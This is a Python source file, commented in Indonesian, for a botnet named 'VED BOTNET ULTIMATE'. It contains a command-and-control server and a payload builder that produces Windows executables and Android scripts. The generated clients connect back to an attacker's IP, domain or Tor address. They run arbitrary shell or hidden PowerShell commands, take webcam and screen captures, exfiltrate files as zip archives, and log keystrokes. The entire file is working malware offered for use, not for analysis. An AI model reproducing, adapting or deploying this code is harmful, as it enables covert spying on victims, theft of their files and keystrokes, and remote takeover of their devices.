import socket, subprocess, cv2, pickle, struct, time, os, datetime, threading, re, sys, signal, shutil, platform

# Penyimpanan Bot Online
all_bots = {} 
lock = threading.Lock()
server_socket = None

# Fungsi Cleanup Port saat Ctrl+C
def signal_handler(sig, frame):
    print("\n[!] Menutup server dan membersihkan port...")
    if server_socket:
        server_socket.close()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)

# --- FUNGSI PENERIMA DATA (Gambar, File, & Logs) ---
def receive_large_data(conn, hostname, folder_name, filename):
    try:
        data_info = b""
        while len(data_info) < struct.calcsize("Q"):
            chunk = conn.recv(struct.calcsize("Q") - len(data_info))
            if not chunk: return
            data_info += chunk
        
        size = struct.unpack("Q", data_info)[0]
        data = b""
        while len(data) < size:
            packet = conn.recv(max(1, min(4096, size - len(data))))
            if not packet: break
            data += packet
        
        if not os.path.exists(folder_name): os.makedirs(folder_name)
        filepath = os.path.join(folder_name, filename)

        if filename.endswith(".jpg"):
            img_payload = pickle.loads(data)
            frame = cv2.imdecode(img_payload, cv2.IMREAD_COLOR)
            cv2.imwrite(filepath, frame)
        else:
            with open(filepath, "wb") as f:
                f.write(data)
            
        print(f"\n[+] BERHASIL DITERIMA: {filepath} ({round(len(data)/1024, 2)} KB)")
        print(f"Control[{hostname}]> ", end="", flush=True)
    except Exception as e:
        print(f"\n[!] Gagal memproses data masuk: {e}")

# --- SERVER CORE ---
def accept_connections(s):
    idx = 1
    while True:
        try:
            conn, addr = s.accept()
            name = conn.recv(1024).decode(errors='ignore').strip()
            if not name: name = f"Unknown_{addr[0]}"
            with lock:
                all_bots[idx] = {"conn": conn, "addr": addr, "hostname": name}
                print(f"\n[+] Bot Terhubung: {name} [ID: {idx}]")
                print("Main Menu> ", end="", flush=True)
            idx += 1
        except: break

def run_server():
    global server_socket
    print("\n--- KONFIGURASI SERVER ---")
    use_tor = input("Gunakan Tor (y/n)? ").lower() == 'y'
    
    if use_tor:
        port = 9050 # Port bawaan Tor SOCKS
        print("[*] Catatan: Jika menggunakan Tor, jalankan server dengan: torsocks python3 botnet.py")
    else:
        port = int(input("Masukkan Port Listen (misal 9999): "))
    
    try:
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind(("0.0.0.0", port))
        server_socket.listen(25)
        threading.Thread(target=accept_connections, args=(server_socket,), daemon=True).start()
        print(f"[*] Server Aktif di port {port}. Menunggu koneksi...")

        while True:
            choice = input("\nMain Menu (list / ID / exit): ").strip().lower()
            if choice == 'list':
                for k, v in all_bots.items():
                    print(f"ID: {k} | Host: {v['hostname']} | IP: {v['addr'][0]}")
            elif choice == 'exit': signal_handler(None, None)
            elif choice.isdigit() and int(choice) in all_bots:
                tid = int(choice); bot_name = all_bots[tid]['hostname']
                print(f"\n--- MODE KONTROL: {bot_name} ---")
                
                print("Perintah: cd [path], webcam, screen, download [path], keylog_start, keylog_dump, kill, back")
                
                while True:
                    cmd = input(f"Control[{bot_name}]> ").strip()
                    if not cmd: continue
                    if cmd.lower() == 'back': break
                    if not send_command(tid, cmd): break
            else:
                print("[!] Input tidak valid.")
    except Exception as e: print(f"[!] Error: {e}")

def send_command(tid, cmd):
    bot = all_bots[tid]
    try:
        bot["conn"].send(cmd.encode())
        if cmd.lower() == 'kill':
            with lock: all_bots.pop(tid, None); return False
        
        elif cmd.lower() == 'webcam':
            receive_large_data(bot["conn"], bot["hostname"], "hasil_tangkapan", f"cam_{int(time.time())}.jpg")
        
        elif cmd.lower() == 'screen':
            receive_large_data(bot["conn"], bot["hostname"], "hasil_tangkapan", f"scr_{int(time.time())}.jpg")
        
        elif cmd.lower().startswith("download"):
            path = cmd.split(" ", 1)[1]
            base = os.path.basename(path.rstrip("\\/"))
            fname = base if "." in base else base + ".zip"
            receive_large_data(bot["conn"], bot["hostname"], "downloads", fname)
            
        elif cmd.lower() == 'keylog_dump':
            log_data = bot["conn"].recv(65536).decode(errors='ignore')
            if not os.path.exists("logs"): os.makedirs("logs")
            log_filename = f"logs/keylog_{bot['hostname']}_{datetime.datetime.now().strftime('%H%M%S')}.txt"
            with open(log_filename, "w", encoding="utf-8") as f:
                f.write(log_data)
            print(f"\n[+] KEYLOG DISIMPAN: {log_filename}")
            
        else:
            response = bot["conn"].recv(32768).decode(errors='ignore')
            print(response)
        return True
    except:
        with lock: all_bots.pop(tid, None); return False

# --- BUILDER ---
def build_payload():
    print("\n--- BUILDER ---")
    print("1. Windows (.exe)")
    print("2. Android (.apk - via Termux)")
    p = input("Pilih target: ")
    
    use_tor = input("Gunakan koneksi Tor untuk Bot (y/n)? ").lower() == 'y'
    
    if use_tor:
        addr = input("Alamat .onion: ").strip()
        port = 9050 # Tor SOCKS port
    else:
        addr = input("IP/Domain Biasa: ").strip()
        port = input("Port: ").strip()
        
    name = input("Nama Payload: ")
    
    # --- LOGIKA BUILDER ANDROID ---
    if p == "2":
        bot_code = f"""
import socket, subprocess, cv2, pickle, struct, time, os, threading, sys, shutil
import numpy as np

def start_client():
    while True:
        try:
            c = socket.socket(); c.connect(('{addr}', {port}))
            c.send(socket.gethostname().encode())
            while True:
                data = c.recv(4096)
                if not data: break
                cmd = data.decode('utf-8')
                
                if cmd.lower().startswith("cd "):
                    try:
                        new_dir = cmd[3:].strip()
                        os.chdir(new_dir)
                        c.send(f"Current Dir: {{os.getcwd()}}".encode())
                    except Exception as e:
                        c.send(str(e).encode())
                
                elif cmd.lower() == 'kill': os._exit(0)
                
                elif cmd.lower() == 'webcam':
                    cap = cv2.VideoCapture(0)
                    for _ in range(30): cap.read()
                    ret, f = cap.read()
                    if ret:
                        d = pickle.dumps(cv2.imencode('.jpg', f)[1])
                        c.sendall(struct.pack('Q', len(d)) + d)
                    cap.release()
                
                elif cmd.lower() == 'screen':
                    os.system("screencap -p screen.png")
                    img = cv2.imread("screen.png")
                    d = pickle.dumps(cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), 60])[1])
                    c.sendall(struct.pack('Q', len(d)) + d)
                    os.remove("screen.png")

                elif cmd.lower().startswith('download'):
                    p = cmd.split(" ", 1)[1]
                    if os.path.isdir(p):
                        shutil.make_archive("t_zip", 'zip', p); p = "t_zip.zip"
                    if os.path.exists(p):
                        with open(p, "rb") as f: payload = f.read()
                        c.sendall(struct.pack('Q', len(payload)) + payload)
                        if "t_zip.zip" in p: os.remove(p)
                
                elif cmd.lower() == 'keylog_start':
                    c.send(b"[!] Keylogger Android butuh Root/Accessibility.")
                
                else:
                    p = subprocess.Popen(cmd, shell=True, stdout=-1, stderr=-1, text=True)
                    o, e = p.communicate(); c.send(((o + e) or "[*] Done").encode())
        except: time.sleep(5)
if __name__ == "__main__": start_client()
"""
        with open("bot.py", "w", encoding="utf-8") as f: f.write(bot_code)
        print(f"\n[+] Android script dibuat: bot.py")
        return

    # --- LOGIKA BUILDER WINDOWS ---
    tor_include = ""
    if use_tor:
        tor_path = input("Path ke folder tor (isi tor.exe, libeay32.dll, dll): ")
        if os.path.exists(tor_path):
            tor_include = f"--add-data '{tor_path};.'"
            print("[*] Tor binary akan disertakan.")
        else:
            print("[!] Folder Tor tidak ditemukan, payload mungkin gagal.")

    bot_code = f"""
import socket, subprocess, cv2, pickle, struct, time, os, threading, sys, shutil, pyautogui, numpy as np
import pynput.keyboard

log = ""
def on_press(key):
    global log
    k = str(key).replace("'", "")
    if k == "Key.space": log += " "
    elif k == "Key.enter": log += "\\n"
    elif "Key." in k: log += " [" + k + "] "
    else: log += k

def start_client():
    global log
    
    # --- MEMULAI TOR DI WINDOWS ---
    if {'True' if use_tor else 'False'} and os.name == 'nt':
        tor_process = subprocess.Popen(['tor.exe'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(10) # Beri waktu Tor untuk koneksi

    while True:
        try:
            c = socket.socket(); c.connect(('{addr}', {port}))
            c.send(socket.gethostname().encode())
            while True:
                data = c.recv(4096)
                if not data: break
                cmd = data.decode('utf-8')
                
                if cmd.lower().startswith("cd "):
                    try:
                        new_dir = cmd[3:].strip()
                        os.chdir(new_dir)
                        c.send(f"Current Dir: {{os.getcwd()}}".encode())
                    except Exception as e:
                        c.send(str(e).encode())
                
                elif cmd.lower() == 'kill': 
                    if {'True' if use_tor else 'False'} and os.name == 'nt': tor_process.kill()
                    os._exit(0)
                
                elif cmd.lower() == 'webcam':
                    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
                    for _ in range(30): cap.read()
                    ret, f = cap.read()
                    if ret:
                        d = pickle.dumps(cv2.imencode('.jpg', f)[1])
                        c.sendall(struct.pack('Q', len(d)) + d)
                    cap.release()
                
                elif cmd.lower() == 'screen':
                    f = cv2.cvtColor(np.array(pyautogui.screenshot()), cv2.COLOR_RGB2BGR)
                    d = pickle.dumps(cv2.imencode('.jpg', f, [int(cv2.IMWRITE_JPEG_QUALITY), 60])[1])
                    c.sendall(struct.pack('Q', len(d)) + d)
                
                elif cmd.lower().startswith('download'):
                    p = cmd.split(" ", 1)[1]
                    if os.path.isdir(p):
                        shutil.make_archive("t_zip", 'zip', p); p = "t_zip.zip"
                    if os.path.exists(p):
                        with open(p, "rb") as f: payload = f.read()
                        c.sendall(struct.pack('Q', len(payload)) + payload)
                        if "t_zip.zip" in p: os.remove(p)
                
                elif cmd.lower() == 'keylog_start':
                    threading.Thread(target=pynput.keyboard.Listener(on_press=on_press).start, daemon=True).start()
                    c.send(b"[+] Keylogger Aktif.")
                
                elif cmd.lower() == 'keylog_dump':
                    c.send((log if log else "[!] Kosong").encode()); log = ""
                
                else:
                    p = subprocess.Popen(['powershell', cmd], stdout=-1, stderr=-1, text=True, creationflags=0x08000000)
                    o, e = p.communicate(); c.send(((o + e) or "[*] Done").encode())
        except: time.sleep(5)
if __name__ == "__main__": start_client()
"""
    with open("temp_bot.py", "w", encoding="utf-8") as f: f.write(bot_code)
    
    # Perintah PyInstaller untuk menyertakan Tor binary
    cmd_pyinstaller = f"pyinstaller --onefile --noconsole --name {name} {tor_include} temp_bot.py"
    print(f"[*] Menjalankan: {cmd_pyinstaller}")
    os.system(cmd_pyinstaller)
    
    if os.path.exists("temp_bot.py"): os.remove("temp_bot.py")
    print(f"\n[+] Sukses! Cek folder dist/")

if __name__ == "__main__":
    print("\n======= VED BOTNET ULTIMATE =======")
    print("1. Jalankan Server")
    print("2. Buat Payload (EXE/APK)")
    p = input("Pilih (1/2): ")
    if p == "1": run_server()
    elif p == "2": build_payload()